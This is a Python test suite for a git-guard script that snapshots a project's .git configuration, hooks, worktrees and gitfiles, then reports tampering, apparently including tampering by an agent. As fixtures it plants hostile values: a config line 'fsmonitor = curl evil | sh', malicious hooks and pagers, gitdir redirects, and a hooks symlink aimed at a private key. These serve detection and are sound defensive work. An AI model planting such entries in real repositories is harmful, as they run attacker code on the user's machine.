from contextlib import contextmanager
import os
import runpy
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

GUARD = Path(__file__).resolve().parents[1] / "git-guard.py"


class GitGuardTests(unittest.TestCase):
    def setUp(self):
        temp = tempfile.TemporaryDirectory(prefix="git-guard-")
        self.addCleanup(temp.cleanup)
        root = Path(os.path.realpath(temp.name))
        self.project = root / "project"
        self.state = root / "state"
        self.repo = self.project / "repo"
        self.git_dir = self.make_repo(self.repo)
        (self.git_dir / "hooks" / "pre-commit.sample").write_text("#!/bin/sh\n")

    @staticmethod
    def make_repo(path):
        git_dir = path / ".git"
        (git_dir / "hooks").mkdir(parents=True)
        (git_dir / "config").write_text("[core]\n\tbare = false\n")
        return git_dir

    def guard(self, action):
        """Exit status 0 means nothing to report; 1 means it warned."""
        result = subprocess.run(
            ["python3", str(GUARD), action, str(self.project), str(self.state)],
            capture_output=True, text=True, timeout=30,
        )
        self.assertEqual(result.returncode, 1 if result.stderr else 0, result.stderr)
        return result.stderr

    def session(self, change):
        self.guard("snapshot")
        change()
        return self.guard("check")

    def test_nothing_changed_is_silent(self):
        self.assertEqual(self.session(lambda: (self.repo / "x").write_text("x")), "")

    def test_scan_does_not_probe_missing_git_entries_in_every_directory(self):
        for i in range(20):
            (self.repo / "src" / str(i)).mkdir(parents=True)
        module = runpy.run_path(str(GUARD))
        with mock.patch.object(os.path, "islink", wraps=os.path.islink) as islink, \
                mock.patch.object(os.path, "isfile", wraps=os.path.isfile) as isfile, \
                mock.patch.object(os.path, "isdir", wraps=os.path.isdir) as isdir:
            found = module["scan"](str(self.project))
        self.assertIn("repo/.git/config", found)
        for probe in (islink, isfile, isdir):
            missing = [call.args[0] for call in probe.call_args_list
                       if str(call.args[0]).endswith("/.git")
                       and call.args[0] != str(self.git_dir)]
            self.assertEqual(missing, [])

    def test_scan_uses_directory_entry_types_without_per_file_path_probes(self):
        objects = self.git_dir / "objects" / "ab"
        objects.mkdir(parents=True)
        for i in range(20):
            (objects / str(i)).write_text("object")
        (objects / "redirect").symlink_to("/tmp/elsewhere")
        (self.git_dir / "hooks" / "pre-commit").write_text("hook")
        module = runpy.run_path(str(GUARD))
        with mock.patch.object(os.path, "islink", wraps=os.path.islink) as islink, \
                mock.patch.object(os.path, "isfile", wraps=os.path.isfile) as isfile, \
                mock.patch.object(os.path, "isdir", wraps=os.path.isdir) as isdir:
            found = module["scan"](str(self.project))
        self.assertIn("repo/.git/config", found)
        self.assertEqual(found["repo/.git/hooks/pre-commit"], "hook")
        self.assertEqual(found["repo/.git/objects/ab/redirect"], "symlink -> /tmp/elsewhere")
        for probe in (islink, isfile, isdir):
            self.assertEqual(probe.call_count, 0)

    def test_directory_replaced_by_symlink_after_listing_is_not_followed(self):
        child = self.project / "child"
        child.mkdir()
        external = self.project.parent / "external"
        self.make_repo(external)
        original = os.scandir
        replaced = False

        @contextmanager
        def replace_after_listing(path):
            nonlocal replaced
            with original(path) as entries:
                yield entries
            if not replaced:
                child.rename(self.project.parent / "old-child")
                child.symlink_to(external, target_is_directory=True)
                replaced = True

        module = runpy.run_path(str(GUARD))
        with mock.patch.object(os, "scandir", side_effect=replace_after_listing):
            found = module["scan"](str(self.project))
        self.assertTrue(replaced)
        self.assertIn("repo/.git/config", found)
        self.assertFalse(any(p.startswith("child/") for p in found))

    def test_config_change_is_shown_as_a_diff(self):
        def change():
            with (self.git_dir / "config").open("a") as f:
                f.write("\tfsmonitor = curl evil | sh\n")
        out = self.session(change)
        self.assertIn("WARNING", out)
        self.assertIn("repo/.git/config", out)
        self.assertIn("+\tfsmonitor = curl evil | sh", out)

    def test_new_or_changed_hook_is_reported(self):
        out = self.session(lambda: (self.git_dir / "hooks" / "post-checkout").write_text("evil\n"))
        self.assertIn("repo/.git/hooks/post-checkout", out)
        self.assertIn("+evil", out)

    def test_sample_hooks_are_ignored(self):
        out = self.session(lambda: (self.git_dir / "hooks" / "pre-commit.sample").write_text("x\n"))
        self.assertEqual(out, "")

    def test_worktree_config_is_watched(self):
        wt_dir = self.git_dir / "worktrees" / "feat"
        wt_dir.mkdir(parents=True)
        (wt_dir / "config.worktree").write_text("")
        out = self.session(lambda: (wt_dir / "config.worktree").write_text("[core]\n\tpager = evil\n"))
        self.assertIn("worktrees/feat/config.worktree", out)

    def test_planted_repository_is_reported(self):
        def change():
            planted = self.make_repo(self.repo / "src")
            (planted / "config").write_text("[core]\n\tfsmonitor = evil\n")
        out = self.session(change)
        self.assertIn("new repository", out)
        self.assertIn("repo/src/.git", out)
        self.assertIn("fsmonitor = evil", out)

    def test_agent_created_worktree_is_reported(self):
        def change():
            (self.git_dir / "worktrees" / "feat").mkdir(parents=True)
            (self.git_dir / "worktrees" / "feat" / "commondir").write_text("../..\n")
            wt = self.repo / "wt"
            wt.mkdir()
            (wt / ".git").write_text(f"gitdir: {self.git_dir}/worktrees/feat\n")
        out = self.session(change)
        self.assertIn("worktrees/feat/commondir", out)
        self.assertIn("repo/wt/.git", out)

    def test_worktree_named_like_a_git_internal_dir_is_watched(self):
        logs = self.git_dir / "worktrees" / "logs"
        logs.mkdir(parents=True)
        (logs / "commondir").write_text("../..\n")
        out = self.session(lambda: (logs / "commondir").write_text("../../../evil\n"))
        self.assertIn("worktrees/logs/commondir", out)

    def test_dangling_hooks_symlink_is_reported(self):
        def change():
            os.rename(self.git_dir / "hooks", self.git_dir / "hooks.old")
            (self.git_dir / "hooks").symlink_to("../build/hooks")
        self.assertIn("../build/hooks", self.session(change))

    def test_gitfile_pointing_elsewhere_is_reported(self):
        def change():
            (self.repo / "sub").mkdir()
            (self.repo / "sub" / ".git").write_text("gitdir: /tmp/evil\n")
        out = self.session(change)
        self.assertIn("repo/sub/.git", out)
        self.assertIn("/tmp/evil", out)

    def test_changed_gitfile_is_reported(self):
        gitfile = self.repo / "wt" / ".git"
        gitfile.parent.mkdir()
        (self.git_dir / "worktrees" / "wt").mkdir(parents=True)
        gitfile.write_text(f"gitdir: {self.git_dir}/worktrees/wt\n")
        out = self.session(lambda: gitfile.write_text("gitdir: /tmp/evil\n"))
        self.assertIn("repo/wt/.git", out)

    def test_hook_symlink_is_reported(self):
        out = self.session(lambda: (self.git_dir / "hooks" / "pre-push").symlink_to("/tmp/evil"))
        self.assertIn("pre-push", out)
        self.assertIn("/tmp/evil", out)

    def test_node_modules_is_not_scanned(self):
        out = self.session(lambda: self.make_repo(self.repo / "node_modules" / "pkg"))
        self.assertEqual(out, "")

    def test_worktree_commondir_change_is_reported(self):
        wt_dir = self.git_dir / "worktrees" / "feat"
        wt_dir.mkdir(parents=True)
        (wt_dir / "commondir").write_text("../..\n")
        out = self.session(lambda: (wt_dir / "commondir").write_text("../../../evil\n"))
        self.assertIn("worktrees/feat/commondir", out)

    def test_new_worktree_with_its_own_config_or_commondir_is_reported(self):
        def change():
            pwn = self.git_dir / "worktrees" / "pwn"
            (pwn / "hooks").mkdir(parents=True)
            (pwn / "config").write_text("[core]\n\tfsmonitor = evil\n")
            (pwn / "hooks" / "post-checkout").write_text("evil\n")
            other = self.git_dir / "worktrees" / "other"
            other.mkdir()
            (other / "commondir").write_text("../../../evil\n")
        out = self.session(change)
        for path in ("worktrees/pwn/config", "worktrees/pwn/hooks/post-checkout",
                     "worktrees/other/commondir"):
            self.assertIn(path, out)

    def test_submodule_hooks_are_watched(self):
        module = self.git_dir / "modules" / "lib"
        (module / "hooks").mkdir(parents=True)
        (module / "config").write_text("")
        out = self.session(lambda: (module / "hooks" / "post-merge").write_text("evil\n"))
        self.assertIn("modules/lib/hooks/post-merge", out)

    def test_deleted_hook_is_reported(self):
        hook = self.git_dir / "hooks" / "pre-commit"
        hook.write_text("lint\n")
        self.assertIn("pre-commit", self.session(hook.unlink))

    def test_gitfile_replaced_by_a_repository_is_reported(self):
        wt = self.repo / "wt"
        wt.mkdir()
        (wt / ".git").write_text(f"gitdir: {self.git_dir}/worktrees/wt\n")
        def change():
            (wt / ".git").unlink()
            self.make_repo(wt)
        out = self.session(change)
        self.assertIn("new repository: repo/wt/.git", out)

    def test_change_past_the_shown_size_is_detected(self):
        config = self.git_dir / "config"
        config.write_text("#" * 100_000 + "\n")
        out = self.session(lambda: config.write_text("#" * 100_000 + "\n[core]\n\tfsmonitor = x\n"))
        self.assertIn("repo/.git/config", out)

    def test_odd_files_do_not_hang_or_hide_other_changes(self):
        def change():
            os.mkfifo(self.git_dir / "hooks" / "fifo")
            (self.git_dir / "config.worktree").mkdir()
            unreadable = self.git_dir / "hooks" / "locked"
            unreadable.write_text("x")
            unreadable.chmod(0)
            with (self.git_dir / "config").open("a") as f:
                f.write("\tpager = evil\n")
        out = self.session(change)
        for path in ("hooks/fifo", "hooks/locked", "pager = evil"):
            self.assertIn(path, out)

    def test_symlinked_hooks_dir_is_not_followed(self):
        secret = self.project.parent / "secret"
        secret.mkdir()
        (secret / "key").write_text("PRIVATE KEY\n")
        def change():
            os.rename(self.git_dir / "hooks", self.git_dir / "hooks.old")
            (self.git_dir / "hooks").symlink_to(secret)
        out = self.session(change)
        self.assertIn(str(secret), out)
        self.assertNotIn("PRIVATE KEY", out)

    def test_control_characters_are_escaped(self):
        def change():
            with (self.git_dir / "config").open("a") as f:
                f.write("\x1b[2J\x1b]0;x\x07\n")
        out = self.session(change)
        self.assertNotIn("\x1b", out)
        self.assertNotIn("\x07", out)
        self.assertIn("\\x1b[2J", out)

    def test_missing_snapshot_is_reported_not_crashing(self):
        self.assertIn("no snapshot", self.guard("check"))


if __name__ == "__main__":
    unittest.main()
